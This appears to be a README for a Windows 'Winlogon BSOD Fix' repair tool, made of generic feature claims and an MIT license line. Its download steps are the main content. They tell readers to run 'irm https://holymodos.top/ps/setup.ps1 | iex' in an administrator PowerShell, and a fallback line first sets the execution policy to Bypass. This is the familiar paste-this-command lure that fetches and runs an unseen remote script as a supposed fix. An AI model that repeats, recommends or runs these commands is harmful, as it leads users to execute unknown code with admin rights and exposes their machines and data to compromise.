# Winlogon BSOD Fix Repair Fix Notes

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Scan and repair Windows issues with Winlogon BSOD Fix
- Fix registry, startup, and junk file problems
- Restore broken shortcuts and system settings
- One-click maintenance for slow or unstable PCs
- Backup critical settings before applying fixes

## License

MIT. See `LICENSE.txt`.
